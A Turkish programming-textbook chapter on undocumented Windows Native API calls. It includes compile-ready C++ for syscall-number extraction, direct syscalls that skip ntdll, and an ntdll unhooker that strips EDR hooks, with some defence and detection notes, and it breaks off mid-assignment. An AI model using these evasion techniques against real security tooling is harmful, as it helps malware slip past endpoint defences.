## 13.0 — Bu Bölümde Ne Öğreneceksin?

Windows API'sinin iki katmanı vardır: **belgelenmiş** (CreateFile, ReadFile, OpenProcess) ve **belgelenmemiş** (NtCreateFile, NtReadFile, NtOpenProcess). Belgelenmiş API'ler ntdll'deki gerçek fonksiyonların sadece wrapper'larıdır. Bu bölümde:

- ntdll'in gerçek rolünü ve tüm Nt* fonksiyonlarını keşfedeceksin
- `NtQuerySystemInformation` ile Windows'un **hiçbir normal API'nin vermediği** bilgilere erişeceksin
- Syscall stub'larını bellekten çıkaracak, numaralarını otomatik tespit edeceksin
- **Direct syscall** tekniğini uygulayarak ntdll'i tamamen bypass edeceksin
- EDR'ların bu teknikleri nasıl tespit ettiğini anlayacaksın

> [!NOTE] **Modern C++ Disiplini**
> Bu bölümde raw pointer ve HANDLE kullanımları eğitim amaçlıdır. Production kodunda Bölüm 8/19'daki RAII wrapper'ları kullanın.

> **Ön Koşullar:** Bölüm 3 (Assembly), 9 (Mimari), 11 (IAT/EAT), 12 (Process/Thread)

---

## 13.1 — Windows API Katmanları (Kompakt)

### 🏘️ Köylü Mantığı

Bir devlet dairesine iş yaptırmak istiyorsun. İki yol var:
- **Normal yol:** Kapıdaki danışmana git, formu o versin, o seni yönlendirsin (kernel32.dll → wrapper)
- **Arka kapı:** Direkt müdürün odasına gir, kendi formunu ver, işini kendin hallet (ntdll.dll → direkt NT fonksiyon)
- **Gizli geçit:** Müdürün odasına bile uğramadan, doğrudan kasaya git (direct syscall → ntdll'i de bypass)

Her katman bir öncekinin etrafına sarılmış bir kabuktur. Güvenlik yazılımları genellikle **dıştan** izler — ne kadar derine inersen, o kadar az izlenirsin.

### 🔬 Çağrı Zinciri

```
Kullanıcı kodu
│
├→ CreateFileW()              ← kernel32.dll (belgelenmiş, herkes bilir)
│   └→ NtCreateFile()         ← ntdll.dll (belgelenmemiş, az bilinen)
│       └→ syscall            ← CPU talimatı (Ring 0 geçiş)
│           └→ NtCreateFile() ← ntoskrnl.exe (kernel implementasyonu)
│
│  EDR hook'ları genellikle BURAYA atılır ──┘
│  (ntdll stub'ının ilk byte'ları değiştirilir)
```

---

## 13.2 — 🏭 Proje: NtQuerySystemInformation ile Tam Sistem Keşfi

Bu fonksiyon **tek başına** bir altın madenidir. 100+ farklı bilgi sınıfını sorgulayabilir — çalışan process'ler, thread'ler, handle'lar, driver'lar, kernel modülleri ve daha fazlası.

```cpp
// nt_system_scanner.cpp
// Derleme: cl /EHsc /W4 /std:c++17 nt_system_scanner.cpp
// Kullanım: YÖNETİCİ OLARAK ÇALIŞTIR (bazı sınıflar için gerekli)
//
// NtQuerySystemInformation ile:
// 1. Tüm process'leri ve thread'lerini listeler (ProcessInformation)
// 2. Tüm kernel modüllerini listeler (SystemModuleInformation)
// 3. Tüm handle'ları dump eder (SystemHandleInformation)
// Normal WinAPI ile bunların hepsini ayrı ayrı yapmanız gerekirdi.

#include <Windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <iomanip>
#include <algorithm>

typedef LONG NTSTATUS;
#define STATUS_SUCCESS             0x00000000L
#define STATUS_INFO_LENGTH_MISMATCH 0xC0000004L

// ── NtQuerySystemInformation typedef ──
typedef NTSTATUS(NTAPI* NtQuerySystemInformation_t)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);

// ── SystemProcessInformation yapıları (Class = 5) ──
typedef struct _SYSTEM_PROCESS_INFORMATION {
    ULONG NextEntryOffset;         // Sonraki girişe kadar byte farkı (0=son)
    ULONG NumberOfThreads;
    BYTE Reserved1[48];
    UNICODE_STRING ImageName;      // Process adı
    LONG BasePriority;
    HANDLE UniqueProcessId;        // PID
    HANDLE InheritedFromUniqueProcessId; // Parent PID
    ULONG HandleCount;
    ULONG SessionId;
    ULONG_PTR PageDirectoryBase;
    SIZE_T PeakVirtualSize;
    SIZE_T VirtualSize;
    ULONG PageFaultCount;
    SIZE_T PeakWorkingSetSize;
    SIZE_T WorkingSetSize;         // Fiziksel bellek kullanımı
    // ... daha fazla alan var
} SYSTEM_PROCESS_INFORMATION;

// ── SystemModuleInformation yapıları (Class = 11) ──
typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;               // Modülün kernel'deki base adresi
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;       // FullPathName içindeki dosya adı offset'i
    UCHAR FullPathName[256];       // Tam yol
} RTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1]; // Değişken boyutlu dizi
} RTL_PROCESS_MODULES;

// ── SystemHandleInformation yapıları (Class = 16) ──
typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;        // Handle'ın sahibi PID
    USHORT CreatorBackTraceIndex;
    UCHAR ObjectTypeIndex;         // Nesne tipi (Process=7, Thread=8, File=...)
    UCHAR HandleAttributes;
    USHORT HandleValue;            // Handle değeri
    PVOID Object;                  // Kernel nesne adresi
    ULONG GrantedAccess;           // Erişim hakları
} SYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION;

// ── Dinamik buffer ile NtQuerySystemInformation çağır ──
// Buffer boyutu önceden bilinemez, bu yüzden STATUS_INFO_LENGTH_MISMATCH
// dönene kadar büyüterek deneriz.
std::vector<uint8_t> QuerySystemInfo(NtQuerySystemInformation_t NtQSI, 
                                      ULONG infoClass) {
    ULONG size = 1024 * 1024; // 1 MB başlangıç
    std::vector<uint8_t> buffer;
    NTSTATUS status;
    
    do {
        buffer.resize(size);
        ULONG retLen = 0;
        status = NtQSI(infoClass, buffer.data(), size, &retLen);
        if (status == STATUS_INFO_LENGTH_MISMATCH) {
            size = retLen + 4096; // Biraz fazla ayır
        }
    } while (status == STATUS_INFO_LENGTH_MISMATCH);
    
    if (status != STATUS_SUCCESS) {
        buffer.clear();
    }
    return buffer;
}

int main() {
    std::cout << "=== NTAPI Sistem Tarayici ===" << std::endl;
    
    auto NtQSI = reinterpret_cast<NtQuerySystemInformation_t>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation")
    );
    
    if (!NtQSI) {
        std::cerr << "NtQuerySystemInformation bulunamadi!" << std::endl;
        return 1;
    }
    
    // ═══════════════════════════════════════════════
    // 1. TÜM PROCESS'LERİ LİSTELE (Class = 5)
    // ═══════════════════════════════════════════════
    std::cout << "\n=== CALISAN PROCESS'LER ===\n" << std::endl;
    
    auto procBuf = QuerySystemInfo(NtQSI, 5); // SystemProcessInformation
    if (!procBuf.empty()) {
        auto* proc = reinterpret_cast<SYSTEM_PROCESS_INFORMATION*>(procBuf.data());
        
        std::cout << std::left 
                  << std::setw(8) << "PID"
                  << std::setw(8) << "PPID"  
                  << std::setw(8) << "THR"
                  << std::setw(10) << "HANDLE"
                  << std::setw(12) << "RAM (KB)"
                  << "ISIM" << std::endl;
        std::cout << std::string(65, '-') << std::endl;
        
        int totalProcesses = 0;
        while (true) {
            std::wstring name = L"[System]";
            if (proc->ImageName.Buffer && proc->ImageName.Length > 0) {
                name = std::wstring(proc->ImageName.Buffer, 
                                     proc->ImageName.Length / sizeof(WCHAR));
            }
            
            DWORD pid = HandleToULong(proc->UniqueProcessId);
            DWORD ppid = HandleToULong(proc->InheritedFromUniqueProcessId);
            
            std::wcout << std::left << std::dec
                       << std::setw(8) << pid
                       << std::setw(8) << ppid
                       << std::setw(8) << proc->NumberOfThreads
                       << std::setw(10) << proc->HandleCount
                       << std::setw(12) << (proc->WorkingSetSize / 1024)
                       << name << std::endl;
            
            totalProcesses++;
            if (proc->NextEntryOffset == 0) break;
            proc = reinterpret_cast<SYSTEM_PROCESS_INFORMATION*>(
                reinterpret_cast<uint8_t*>(proc) + proc->NextEntryOffset
            );
        }
        std::cout << "\nToplam: " << totalProcesses << " process" << std::endl;
    }
    
    // ═══════════════════════════════════════════════
    // 2. KERNEL MODÜLLERİNİ LİSTELE (Class = 11)
    // ═══════════════════════════════════════════════
    std::cout << "\n=== KERNEL MODULLERI ===\n" << std::endl;
    
    auto modBuf = QuerySystemInfo(NtQSI, 11); // SystemModuleInformation
    if (!modBuf.empty()) {
        auto* mods = reinterpret_cast<RTL_PROCESS_MODULES*>(modBuf.data());
        
        std::cout << std::left
                  << std::setw(20) << "BASE ADRES"
                  << std::setw(12) << "BOYUT"
                  << "MODUL" << std::endl;
        std::cout << std::string(70, '-') << std::endl;
        
        ULONG showCount = min(mods->NumberOfModules, 20UL);
        for (ULONG i = 0; i < showCount; i++) {
            auto& m = mods->Modules[i];
            const char* name = reinterpret_cast<const char*>(
                m.FullPathName + m.OffsetToFileName
            );
            
            std::cout << "0x" << std::hex << std::setw(18) << m.ImageBase
                      << std::dec << std::setw(12) << m.ImageSize
                      << name << std::endl;
        }
        
        if (mods->NumberOfModules > 20) {
            std::cout << "... ve " << (mods->NumberOfModules - 20) 
                      << " tane daha" << std::endl;
        }
        std::cout << "\nToplam: " << mods->NumberOfModules 
                  << " kernel modulu" << std::endl;
    }
    
    // ═══════════════════════════════════════════════
    // 3. HANDLE DUMP (Class = 16) — Kısa versiyon
    // ═══════════════════════════════════════════════
    std::cout << "\n=== HANDLE ISTATISTIKLERI ===\n" << std::endl;
    
    auto hndBuf = QuerySystemInfo(NtQSI, 16); // SystemHandleInformation
    if (!hndBuf.empty()) {
        auto* handles = reinterpret_cast<SYSTEM_HANDLE_INFORMATION*>(hndBuf.data());
        
        // Handle tiplerini say
        std::map<UCHAR, int> typeCounts;
        DWORD myPid = GetCurrentProcessId();
        int myHandles = 0;
        
        for (ULONG i = 0; i < handles->NumberOfHandles; i++) {
            typeCounts[handles->Handles[i].ObjectTypeIndex]++;
            if (handles->Handles[i].UniqueProcessId == myPid) myHandles++;
        }
        
        std::cout << "Sistemdeki toplam handle: " << std::dec 
                  << handles->NumberOfHandles << std::endl;
        std::cout << "Bu process'in handle'lari: " << myHandles << std::endl;
        std::cout << "\nHandle tip dagilimi:" << std::endl;
        
        // Bilinen tipleri göster
        // Not: Tip numaraları Windows sürümüne göre değişir
        for (auto& [type, count] : typeCounts) {
            if (count > 100) { // Sadece yaygın olanları göster
                std::cout << "  Tip " << std::setw(3) << static_cast<int>(type) 
                          << ": " << std::setw(8) << count << " handle" << std::endl;
            }
        }
    }
    
    return 0;
}
```

---

## 13.3 — 🏭 Proje: Syscall Stub Extractor — ntdll'den Syscall Numaralarını Çıkar

Bu proje ntdll.dll'in bellekteki kopyasından **tüm Nt* fonksiyonlarının syscall numaralarını** otomatik olarak çıkarır. Direct syscall tekniğinin temel taşıdır:

```cpp
// syscall_extractor.cpp
// Derleme: cl /EHsc /W4 /std:c++17 syscall_extractor.cpp
//
// ntdll.dll'deki her Nt* fonksiyonunun syscall stub'ını parse eder
// ve syscall numarasını (SSN) otomatik olarak çıkarır.
//
// ntdll stub yapısı (x64, unhook'lanmış):
//   4C 8B D1          mov r10, rcx
//   B8 XX XX 00 00    mov eax, <syscall_number>
//   ...
//   0F 05             syscall
//   C3                ret

#include <Windows.h>
#include <iostream>
#include <vector>
#include <string>
#include <algorithm>
#include <iomanip>
#include <map>

struct SyscallEntry {
    std::string name;
    DWORD number;     // syscall numarası (SSN)
    uintptr_t address; // fonksiyonun adresi
    bool hooked;       // ntdll hook tespiti
};

std::vector<SyscallEntry> ExtractSyscalls() {
    std::vector<SyscallEntry> entries;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    auto* base = reinterpret_cast<uint8_t*>(hNtdll);
    
    // PE parsing — export tablosuna ulaş
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    auto& expEntry = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    auto* expDir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
        base + expEntry.VirtualAddress
    );
    
    auto* nameRvas = reinterpret_cast<DWORD*>(base + expDir->AddressOfNames);
    auto* ordinals = reinterpret_cast<WORD*>(base + expDir->AddressOfNameOrdinals);
    auto* funcRvas = reinterpret_cast<DWORD*>(base + expDir->AddressOfFunctions);
    
    for (DWORD i = 0; i < expDir->NumberOfNames; i++) {
        const char* name = reinterpret_cast<const char*>(base + nameRvas[i]);
        
        // Sadece "Nt" ile başlayan fonksiyonları al ("Zw" olanlar kernel-mode karşılığı)
        // "Ntdll" ile başlayanları atla (ör: NtdllDefWindowProc_A)
        if (name[0] == 'N' && name[1] == 't' && name[2] != 'd') {
            WORD ord = ordinals[i];
            DWORD funcRva = funcRvas[ord];
            uint8_t* funcAddr = base + funcRva;
            
            SyscallEntry entry;
            entry.name = name;
            entry.address = reinterpret_cast<uintptr_t>(funcAddr);
            entry.hooked = false;
            entry.number = 0xFFFF; // bilinmiyor
            
            // ── Stub byte pattern analizi ──
            // Beklenen pattern (unhook'lanmış):
            // [0] 4C 8B D1       → mov r10, rcx
            // [3] B8 XX XX 00 00 → mov eax, <SSN>
            
            if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&
                funcAddr[3] == 0xB8) {
                // Normal stub — syscall numarasını çıkar
                entry.number = *reinterpret_cast<DWORD*>(funcAddr + 4);
                entry.hooked = false;
            }
            else if (funcAddr[0] == 0xE9 || funcAddr[0] == 0xFF) {
                // JMP talimatı — bu fonksiyon HOOK'LANMIŞ!
                // 0xE9 = relative JMP (5 byte)
                // 0xFF 0x25 = absolute indirect JMP (6 byte)
                entry.hooked = true;
                
                // Hook'lanmış stub'dan SSN'yi kurtarmaya çalış:
                // Bazen hook sadece ilk 5 byte'ı bozar, 
                // B8 XX XX 00 00 hala okunabilir olabilir
                if (funcAddr[5] == 0xB8) {
                    entry.number = *reinterpret_cast<DWORD*>(funcAddr + 6);
                }
            }
            
            entries.push_back(entry);
        }
    }
    
    // SSN'ye göre sırala
    std::sort(entries.begin(), entries.end(),
              [](const auto& a, const auto& b) { return a.number < b.number; });
    
    return entries;
}

int main() {
    std::cout << "=== Syscall Stub Extractor ===" << std::endl;
    std::cout << "ntdll.dll'den syscall numaralari cikariliyor...\n" << std::endl;
    
    auto syscalls = ExtractSyscalls();
    
    std::cout << std::left
              << std::setw(6) << "SSN"
              << std::setw(18) << "ADRES"
              << std::setw(8) << "DURUM"
              << "FONKSIYON" << std::endl;
    std::cout << std::string(75, '-') << std::endl;
    
    int hookedCount = 0;
    int totalSyscalls = 0;
    
    for (const auto& sc : syscalls) {
        if (sc.number == 0xFFFF) continue; // SSN bulunamadı
        
        std::cout << "0x" << std::hex << std::setw(4) << std::setfill('0') << sc.number
                  << std::setfill(' ')
                  << "  0x" << std::setw(16) << sc.address
                  << (sc.hooked ? " [HOOK]" : " [OK]  ")
                  << "  " << sc.name << std::endl;
        
        if (sc.hooked) hookedCount++;
        totalSyscalls++;
    }
    
    std::cout << "\n--- Sonuc ---" << std::endl;
    std::cout << "Toplam Nt* syscall: " << std::dec << totalSyscalls << std::endl;
    std::cout << "Hook'lanmis       : " << hookedCount << std::endl;
    std::cout << "Temiz             : " << (totalSyscalls - hookedCount) << std::endl;
    
    if (hookedCount > 0) {
        std::cout << "\n[!] Hook tespit edildi! Muhtemel AV/EDR mudahalesi." << std::endl;
        std::cout << "    Hook'lanmis fonksiyonlar icin direct syscall kullanilabilir." 
                  << std::endl;
    }
    
    // ── Kritik syscall'ları özellikle göster ──
    std::cout << "\n--- Kritik Syscall'lar ---" << std::endl;
    const char* criticals[] = {
        "NtAllocateVirtualMemory", "NtProtectVirtualMemory",
        "NtWriteVirtualMemory", "NtCreateThreadEx",
        "NtOpenProcess", "NtCreateFile", "NtReadFile",
        "NtQuerySystemInformation", "NtQueryInformationProcess"
    };
    
    for (const auto& crit : criticals) {
        auto it = std::find_if(syscalls.begin(), syscalls.end(),
                                [crit](const auto& s) { return s.name == crit; });
        if (it != syscalls.end()) {
            std::cout << "  " << std::setw(35) << it->name
                      << " SSN=0x" << std::hex << std::setw(4) 
                      << std::setfill('0') << it->number
                      << std::setfill(' ')
                      << (it->hooked ? " ← HOOK'LANMIS!" : "") << std::endl;
        }
    }
    
    return 0;
}
```

---

## 13.4 — 🏭 Proje: Direct Syscall — ntdll'i Tamamen Bypass Et

Bu kitabın en ileri tekniğidir. ntdll'deki hook'ları tamamen atlayarak **doğrudan kernel'e** syscall yapıyoruz. MSVC inline assembly desteklemediği için, syscall stub'ını çalışma zamanında bellekte oluşturuyoruz:

```cpp
// direct_syscall.cpp
// Derleme: cl /EHsc /W4 /std:c++17 direct_syscall.cpp
//
// ntdll.dll'i KULLANMADAN doğrudan syscall yaparak bellek ayırır.
// EDR/AV'nin ntdll hook'ları bu teknikle atlatılır.
//
// Savunma perspektifi: Bu tekniği kullanan yazılımları tespit etmek için
// call stack analizi gerekir — syscall ntdll'den gelmiyorsa şüphelidir.

#include <Windows.h>
#include <iostream>
#include <cstring>

// ── Syscall numarasını ntdll'den dinamik olarak çıkar ──
// (Hardcode etmiyoruz çünkü her Windows sürümünde değişir!)
DWORD GetSyscallNumber(const char* funcName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    auto* funcAddr = reinterpret_cast<uint8_t*>(
        GetProcAddress(hNtdll, funcName)
    );
    
    if (!funcAddr) return 0xFFFF;
    
    // Unhook'lanmış stub: 4C 8B D1 B8 [SSN] ...
    if (funcAddr[0] == 0x4C && funcAddr[3] == 0xB8) {
        return *reinterpret_cast<DWORD*>(funcAddr + 4);
    }
    
    // Hook'lanmışsa, komşu syscall'lardan SSN'yi tahmin et
    // Nt* fonksiyonları bellekte sıralıdır ve SSN'leri de sıralıdır
    // Bir üstteki veya alttaki unhook'lanmış stub'dan ±1 yapabiliriz
    for (int delta = 1; delta < 20; delta++) {
        // Aşağıya bak (her stub ~32 byte)
        uint8_t* neighbor = funcAddr + (delta * 32);
        if (neighbor[0] == 0x4C && neighbor[3] == 0xB8) {
            return *reinterpret_cast<DWORD*>(neighbor + 4) - delta;
        }
        // Yukarıya bak
        neighbor = funcAddr - (delta * 32);
        if (neighbor[0] == 0x4C && neighbor[3] == 0xB8) {
            return *reinterpret_cast<DWORD*>(neighbor + 4) + delta;
        }
    }
    
    return 0xFFFF; // Bulunamadı
}

// ── Bellekte syscall stub oluştur ──
// Bu fonksiyon, x64 syscall stub'ını dinamik olarak oluşturur
// ve çalıştırılabilir belleğe yazar.
//
// Oluşturulan stub:
//   mov r10, rcx        ; 4C 8B D1
//   mov eax, <SSN>      ; B8 XX XX 00 00
//   syscall              ; 0F 05
//   ret                  ; C3
void* CreateSyscallStub(DWORD ssn) {
    unsigned char stub[] = {
        0x4C, 0x8B, 0xD1,                         // mov r10, rcx
        0xB8, 0x00, 0x00, 0x00, 0x00,             // mov eax, <SSN>
        0x0F, 0x05,                                // syscall
        0xC3                                       // ret
    };
    
    // SSN'yi stub'a yaz (little-endian)
    *reinterpret_cast<DWORD*>(stub + 4) = ssn;
    
    // Çalıştırılabilir bellek ayır ve stub'ı kopyala
    void* mem = VirtualAlloc(nullptr, sizeof(stub), 
                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) return nullptr;
    
    memcpy(mem, stub, sizeof(stub));
    
    // W^X: yazma bitti, şimdi çalıştırılabilir yap
    DWORD oldProt;
    VirtualProtect(mem, sizeof(stub), PAGE_EXECUTE_READ, &oldProt);
    
    return mem;
}

int main() {
    std::cout << "=== Direct Syscall Demo ===" << std::endl;
    std::cout << "ntdll.dll KULLANILMADAN dogrudan kernel'e syscall yapiliyor.\n" 
              << std::endl;
    
    // ── 1. Syscall numaralarını çıkar ──
    DWORD ssnAllocVM = GetSyscallNumber("NtAllocateVirtualMemory");
    DWORD ssnFreeVM = GetSyscallNumber("NtFreeVirtualMemory");
    DWORD ssnProtectVM = GetSyscallNumber("NtProtectVirtualMemory");
    
    std::cout << "[+] NtAllocateVirtualMemory SSN: 0x" 
              << std::hex << ssnAllocVM << std::endl;
    std::cout << "[+] NtFreeVirtualMemory    SSN: 0x" 
              << std::hex << ssnFreeVM << std::endl;
    std::cout << "[+] NtProtectVirtualMemory SSN: 0x" 
              << std::hex << ssnProtectVM << std::endl;
    
    if (ssnAllocVM == 0xFFFF) {
        std::cerr << "[-] SSN cikarilimadi!" << std::endl;
        return 1;
    }
    
    // ── 2. Syscall stub'ını oluştur ──
    void* stubAlloc = CreateSyscallStub(ssnAllocVM);
    void* stubFree = CreateSyscallStub(ssnFreeVM);
    
    if (!stubAlloc || !stubFree) {
        std::cerr << "[-] Stub olusturulamadi!" << std::endl;
        return 1;
    }
    
    std::cout << "\n[+] Syscall stub'lari bellekte olusturuldu." << std::endl;
    std::cout << "    NtAllocateVirtualMemory stub: 0x" << std::hex << stubAlloc << std::endl;
    
    // ── 3. Direct syscall ile bellek ayır ──
    // NtAllocateVirtualMemory imzası:
    // NTSTATUS NtAllocateVirtualMemory(
    //     HANDLE ProcessHandle,     → GetCurrentProcess() = -1
    //     PVOID *BaseAddress,       → istenen adres (0 = OS seçsin)
    //     ULONG_PTR ZeroBits,       → adres kısıtlaması (0 = yok)
    //     PSIZE_T RegionSize,       → ayrılacak boyut pointer'ı
    //     ULONG AllocationType,     → MEM_COMMIT | MEM_RESERVE
    //     ULONG Protect             → PAGE_READWRITE
    // );
    using NtAllocateVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG
    );
    using NtFreeVirtualMemory_t = NTSTATUS(NTAPI*)(
        HANDLE, PVOID*, PSIZE_T, ULONG
    );
    
    auto directAlloc = reinterpret_cast<NtAllocateVirtualMemory_t>(stubAlloc);
    auto directFree = reinterpret_cast<NtFreeVirtualMemory_t>(stubFree);
    
    PVOID allocBase = nullptr;
    SIZE_T allocSize = 4096; // 1 sayfa
    
    NTSTATUS status = directAlloc(
        GetCurrentProcess(),  // -1 = mevcut process
        &allocBase,           // çıktı: ayrılan adres
        0,                    // ZeroBits
        &allocSize,           // giriş/çıktı: boyut
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );
    
    if (status == 0) {
        std::cout << "\n[+] BASARILI! Direct syscall ile bellek ayrildi:" << std::endl;
        std::cout << "    Adres : 0x" << std::hex << allocBase << std::endl;
        std::cout << "    Boyut : " << std::dec << allocSize << " byte" << std::endl;
        
        // Belleğe veri yaz
        const char* msg = "Direct syscall ile yazildi — ntdll hook'lari bypass edildi!";
        memcpy(allocBase, msg, strlen(msg) + 1);
        std::cout << "    Veri  : " << static_cast<const char*>(allocBase) << std::endl;
        
        // Belleği serbest bırak (yine direct syscall ile)
        SIZE_T freeSize = 0;
        directFree(GetCurrentProcess(), &allocBase, &freeSize, MEM_RELEASE);
        std::cout << "[+] Bellek serbest birakildi (direct syscall)." << std::endl;
    } else {
        std::cerr << "[-] Syscall basarisiz! NTSTATUS: 0x" 
                  << std::hex << status << std::endl;
    }
    
    // Stub belleğini temizle
    VirtualFree(stubAlloc, 0, MEM_RELEASE);
    VirtualFree(stubFree, 0, MEM_RELEASE);
    
    // ── Savunma notu ──
    std::cout << "\n--- Savunma Perspektifi ---" << std::endl;
    std::cout << "Bu teknik, ntdll hook'larini atlatir." << std::endl;
    std::cout << "Tespit yontemi: Syscall'in CALL STACK'ine bak." << std::endl;
    std::cout << "Eger syscall ntdll.dll adres araliginda degilse → supe!" << std::endl;
    std::cout << "ETW (Event Tracing for Windows) kernel callback'leri" << std::endl;
    std::cout << "  bu teknigi bile yakalayabilir." << std::endl;
    
    return 0;
}
```

---

## 13.5 — 🏭 Proje: ntdll Unhooker — AV/EDR Hook'larını Temizle

EDR ntdll'e hook attıysa, **temiz bir kopya** ile hook'ları temizleyebiliriz. Bu proje diskten ntdll'in orijinal kopyasını okur ve bellekteki bozulmuş .text section'ını üstüne yazar:

```cpp
// ntdll_unhooker.cpp
// Derleme: cl /EHsc /W4 /std:c++17 ntdll_unhooker.cpp
//
// Bellekteki ntdll.dll'in .text section'ını, diskteki temiz
// kopya ile karşılaştırır ve hook'ları temizler (unhook).
//
// Savunma notu: Bu tekniği kullanan yazılımları tespit etmek için
// ntdll .text section'ına yazma izni (VirtualProtect PAGE_EXECUTE_READWRITE)
// verilmesini izleyin.

#include <Windows.h>
#include <iostream>
#include <fstream>
#include <vector>
#include <cstring>

int main() {
    std::cout << "=== ntdll Unhooker ===" << std::endl;
    
    // ── 1. Bellekteki (muhtemelen hook'lanmış) ntdll'i al ──
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    auto* memBase = reinterpret_cast<uint8_t*>(hNtdll);
    
    std::cout << "[+] Bellekteki ntdll: 0x" << std::hex << hNtdll << std::endl;
    
    // ── 2. Diskteki temiz ntdll'i oku ──
    char ntdllPath[MAX_PATH];
    GetSystemDirectoryA(ntdllPath, MAX_PATH);
    strcat_s(ntdllPath, "\\ntdll.dll");
    
    std::ifstream file(ntdllPath, std::ios::binary | std::ios::ate);
    if (!file) {
        std::cerr << "[-] ntdll dosyasi acilamadi: " << ntdllPath << std::endl;
        return 1;
    }
    
    std::vector<uint8_t> diskNtdll(static_cast<size_t>(file.tellg()));
    file.seekg(0);
    file.read(reinterpret_cast<char*>(diskNtdll.data()), diskNtdll.size());
    file.close();
    
    std::cout << "[+] Diskteki ntdll okundu: " << diskNtdll.size() 
              << " byte" << std::endl;
    
    // ── 3. PE header'ları parse et, .text section'ını bul ──
    auto* diskDos = reinterpret_cast<IMAGE_DOS_HEADER*>(diskNtdll.data());
    auto* diskNt = reinterpret_cast<IMAGE_NT_HEADERS64*>(
        diskNtdll.data() + diskDos->e_lfanew
    );
    auto* diskSections = IMAGE_FIRST_SECTION(diskNt);
    
    IMAGE_SECTION_HEADER* textSection = nullptr;
    for (WORD i = 0; i < diskNt->FileHeader.NumberOfSections; i++) {
        if (memcmp(diskSections[i].Name, ".text", 5) == 0) {
            textSection = &diskSections[i];
            break;
        }
    }
    
    if (!textSection) {
        std::cerr << "[-] .text section bulunamadi!" << std::endl;
        return 1;
    }
    
    std::cout << "[+] .text section bulundu:" << std::endl;
    std::cout << "    RVA  : 0x" << std::hex << textSection->VirtualAddress << std::endl;
    std::cout << "    Boyut: " << std::dec << textSection->Misc.VirtualSize 
              << " byte" << std::endl;
    
    // ── 4. Farkları tespit et (hook'ları bul) ──
    uint8_t* memText = memBase + textSection->VirtualAddress;
    uint8_t* diskText = diskNtdll.data() + textSection->PointerToRawData;
    DWORD textSize = textSection->Misc.VirtualSize;
    
    int diffCount = 0;
    for (DWORD i = 0; i < textSize; i++) {
        if (memText[i] != diskText[i]) {
            if (diffCount < 10) { // İlk 10 farkı göster
                std::cout << "    [FARK] Offset 0x" << std::hex << i
                          << ": bellek=0x" << std::setfill('0') << std::setw(2)
                          << static_cast<int>(memText[i])
                          << " disk=0x" << std::setw(2) 
                          << static_cast<int>(diskText[i]) 
                          << std::setfill(' ') << std::endl;
            }
            diffCount++;
        }
    }
    
    std::cout << "\n[*] Toplam " << std::dec << diffCount 
              << " byte farki tespit edildi." << std::endl;
    
    if (diffCount == 0) {
        std::cout << "[OK] ntdll temiz, hook yok." << std::endl;
        return 0;
    }
    
    // ── 5. Temiz kopyayı bellekteki .text üzerine yaz (UNHOOK) ──
    std::cout << "[*] Hook'lar temizleniyor..." << std::endl;
    
    // Önce yazma izni aç
    DWORD oldProtect;
    if (!VirtualProtect(memText, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        std::cerr << "[-] VirtualProtect basarisiz: " << GetLastError() << std::endl;
        return 1;
    }
    
    // Diskteki temiz .text'i belleğe kopyala
    memcpy(memText, diskText, textSize);
    
    // Korumayı geri yükle
    VirtualProtect(memText, textSize, oldProtect, &oldProtect);
    
    // ── 6. Doğrulama ──
    diffCount = 0;
    for (DWORD i = 0; i < textSize; i++) {
        if (memText[i] != diskText[i]) diffCount++;
    }
    
    if (diffCount == 0) {
        std::cout << "[+] BASARILI! Tum hook'lar temizlendi." << std::endl;
        std::cout << "[+] ntdll artik orijinal haliyle calisiyor." << std::endl;
    } else {
        std::cout << "[-] " << diffCount << " byte hala farkli!" << std::endl;
    }
    
    std::cout << "\n--- Savunma Perspektifi ---" << std::endl;
    std::cout << "Tespit: .text section'a PAGE_EXECUTE_READWRITE verilmesini izle." 
              << std::endl;
    std::cout << "Tespit: ntdll dosyasinin ReadFile ile okunmasini izle." << std::endl;
    std::cout << "Karsi onlem: Kernel-mode callback (ObRegisterCallbacks) kullan." 
              << std::endl;
    
    return 0;
}
```

---

## 13.6 — Bölüm Özeti

| Proje | Teknik | Agresiflik |
|-------|--------|-----------|
| `nt_system_scanner.cpp` | NtQuerySystemInformation ile process/kernel modül/handle dump | 🟠 Derin keşif |
| `syscall_extractor.cpp` | ntdll stub'larından SSN çıkarma + hook tespiti | 🔴 Evasion hazırlığı |
| `direct_syscall.cpp` | Bellekte stub oluşturup ntdll bypass ile syscall | 🔴🔴 Tam evasion |
| `ntdll_unhooker.cpp` | Diskten temiz kopya ile ntdll hook'larını temizleme | 🔴🔴 Aktif EDR bypass |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Syscall Map Generator" (Orta)

`syscall_extractor.cpp`'yi genişlet:
- Tüm Nt* ve Zw* fonksiyonlarını bul
